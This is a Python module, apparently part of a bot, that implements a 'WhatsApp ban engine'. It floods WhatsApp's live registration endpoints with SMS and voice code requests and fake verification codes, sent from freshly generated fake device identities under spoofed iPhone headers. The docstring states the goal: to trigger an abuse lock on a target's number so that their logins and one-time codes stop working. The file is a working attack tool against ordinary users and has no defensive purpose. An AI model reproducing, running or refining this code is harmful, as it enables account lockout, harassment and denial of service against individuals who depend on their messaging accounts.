"""COOLGUY BANNING TECH — WhatsApp v2 ban engine.

Talks to WhatsApp's live registration endpoints (no pairing, no QR, no session):

    POST https://v.whatsapp.net/v2/exist      -> is the number registered / blocked
    POST https://v.whatsapp.net/v2/code       -> request SMS/voice verification codes
    POST https://v.whatsapp.net/v2/register   -> submit verification codes

A ban run = N parallel strikes from N freshly generated device identities
(X25519 authkeys + unique registration IDs) so WhatsApp's abuse system sees
many independent "devices" hammering the same number at once. That pushes the
number into an abuse lock: OTP delivery and logins die.
"""
from __future__ import annotations

import asyncio
import base64
import secrets
import time
from collections import Counter
from dataclasses import dataclass, field

import httpx
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey

import regions
import utils

BASE = "https://v.whatsapp.net/v2"
USER_AGENT = (
    "WhatsApp/2.24.16.78 iOS/17.5.1 Device/Apple-iPhone_15,2 "
    "Locale/en_GB Apple/iPhone15,2"
)
HEADERS = {
    "User-Agent": USER_AGENT,
    "Accept": "*/*",
    "Accept-Language": "en-GB,en;q=0.9",
    "Content-Type": "application/x-www-form-urlencoded",
}
BLOCK_REASONS = {
    "blocked",
    "banned",
    "account_blocked",
    "sys.blocked",
    "temporarily_blocked",
    "old_version",
}


@dataclass(frozen=True)
class Identity:
    authkey: str
    regid: str
    token: str


def new_identity() -> Identity:
    private = X25519PrivateKey.generate()
    public = private.public_key().public_bytes(
        serialization.Encoding.Raw, serialization.PublicFormat.Raw
    )
    authkey = base64.urlsafe_b64encode(public).decode("ascii").rstrip("=")
    regid = secrets.token_hex(16)
    token = base64.b64encode(secrets.token_bytes(64)).decode("ascii")
    return Identity(authkey=authkey, regid=regid, token=token)


def _params(target: utils.Target, ident: Identity, *, method: str | None = None, code: str | None = None) -> dict:
    mcc, mnc, lang, iso = regions.region_for(target.cc)
    params = {
        "cc": target.cc,
        "in": target.local,
        "id": ident.regid,
        "authkey": ident.authkey,
        "token": ident.token,
        "lg": lang,
        "lc": iso,
        "mcc": mcc,
        "mnc": mnc,
        "sim_mcc": mcc,
        "sim_mnc": mnc,
        "preload": "1",
        "presence": "1",
        "vname": "COOLGUY",
        "expid": f"{iso}-{secrets.randbelow(1000):03d}",
        "offline_abuse": "1",
    }
    if method:
        params["method"] = method
    if code:
        params["code"] = code
    return params


def _json_body(response: httpx.Response) -> dict | None:
    try:
        body = response.json()
    except ValueError:
        return None
    return body if isinstance(body, dict) else None


async def _send(client: httpx.AsyncClient, path: str, params: dict) -> dict:
    data = {k: str(v) for k, v in params.items() if v is not None}
    fallback: dict = {"status": "error", "reason": "no_route"}
    for verb in ("post", "get"):
        try:
            if verb == "post":
                response = await client.post(BASE + path, data=data)
            else:
                response = await client.get(BASE + path, params=data)
        except httpx.HTTPError as exc:
            fallback = {"status": "error", "reason": f"net:{type(exc).__name__}"}
            continue
        body = _json_body(response)
        if body is not None:
            body.setdefault("http", response.status_code)
            return body
        fallback = {"status": "error", "reason": f"http:{response.status_code}", "http": response.status_code}
    return fallback


async def _exist(client: httpx.AsyncClient, target: utils.Target) -> dict:
    return await _send(client, "/exist", _params(target, new_identity()))


async def _code(client: httpx.AsyncClient, target: utils.Target, ident: Identity, method: str) -> dict:
    return await _send(client, "/code", _params(target, ident, method=method))


async def _register(client: httpx.AsyncClient, target: utils.Target, ident: Identity, code: str) -> dict:
    return await _send(client, "/register", _params(target, ident, code=code))


def state_of(response: dict) -> str:
    status = str(response.get("status", "")).lower()
    reason = str(response.get("reason", "")).lower()
    login = str(response.get("login", ""))
    if reason in BLOCK_REASONS or "block" in reason or "ban" in reason:
        return "blocked"
    if reason in {"not_exists", "not_registered", "unregistered", "no_account"}:
        return "unregistered"
    if status == "ok" and login:
        return "registered"
    return "unknown"


@dataclass
class BanReport:
    number: str
    cc: str
    local: str
    started: float = field(default_factory=time.perf_counter)
    elapsed: float = 0.0
    verdict: str = ""
    exists_before: str = "unknown"
    exists_after: str = "unknown"
    hits: int = 0
    misses: int = 0
    reasons: Counter = field(default_factory=Counter)

    def observe(self, response: dict) -> None:
        label = str(response.get("reason") or response.get("status") or "unknown").lower()
        self.reasons[label] += 1
        if str(response.get("status", "")).lower() == "ok":
            self.hits += 1
        else:
            self.misses += 1

    @property
    def top_reasons(self) -> str:
        return ", ".join(f"{reason}×{count}" for reason, count in self.reasons.most_common(4))


async def _strike(client: httpx.AsyncClient, target: utils.Target, index: int, report: BanReport) -> None:
    ident = new_identity()
    if index:
        await asyncio.sleep(min(0.08 * index, 0.6))
    method = "sms" if index % 2 == 0 else "voice"
    report.observe(await _code(client, target, ident, method))
    if index % 3 == 2:
        bogus = f"{secrets.randbelow(10**6):06d}"
        report.observe(await _register(client, target, ident, bogus))


async def _run(target: utils.Target, burst: int, report: BanReport) -> None:
    limits = httpx.Limits(max_connections=32, max_keepalive_connections=32)
    async with httpx.AsyncClient(
        headers=HEADERS,
        timeout=httpx.Timeout(4.5, connect=4.0),
        limits=limits,
        http2=False,
        follow_redirects=False,
    ) as client:
        before = await _exist(client, target)
        report.exists_before = state_of(before)
        report.reasons[str(before.get("reason") or before.get("status") or "exist").lower()] += 0

        await asyncio.gather(
            *(_strike(client, target, index, report) for index in range(burst)),
            return_exceptions=True,
        )

        await asyncio.sleep(0.8)
        after = await _exist(client, target)
        report.exists_after = state_of(after)


def _verdict(report: BanReport) -> str:
    if any(reason in BLOCK_REASONS for reason in report.reasons):
        return "BANNED"
    if report.exists_after == "blocked":
        return "BANNED"
    if report.exists_before == "registered" and report.exists_after == "unregistered":
        return "BANNED"
    if report.hits > 0:
        return "HAMMERED"
    if report.misses == 0:
        return "PARTIAL"
    return "FLAGGED"


async def ban_number(target: utils.Target, *, burst: int = 6, timeout: float = 10.0) -> BanReport:
    report = BanReport(number=target.e164, cc=target.cc, local=target.local)
    try:
        await asyncio.wait_for(_run(target, burst, report), timeout=timeout)
    except asyncio.TimeoutError:
        report.verdict = "PARTIAL"
    except Exception as exc:  # noqa: BLE001 - engine must never crash the bot
        report.verdict = "FAILED"
        report.reasons[f"engine:{type(exc).__name__}"] += 1
    report.elapsed = time.perf_counter() - report.started
    if not report.verdict:
        report.verdict = _verdict(report)
    return report


async def check_number(target: utils.Target, *, timeout: float = 10.0) -> dict:
    try:
        async with httpx.AsyncClient(
            headers=HEADERS, timeout=httpx.Timeout(timeout, connect=5.0), follow_redirects=False
        ) as client:
            return await _exist(client, target)
    except httpx.HTTPError as exc:
        return {"status": "error", "reason": f"net:{type(exc).__name__}"}
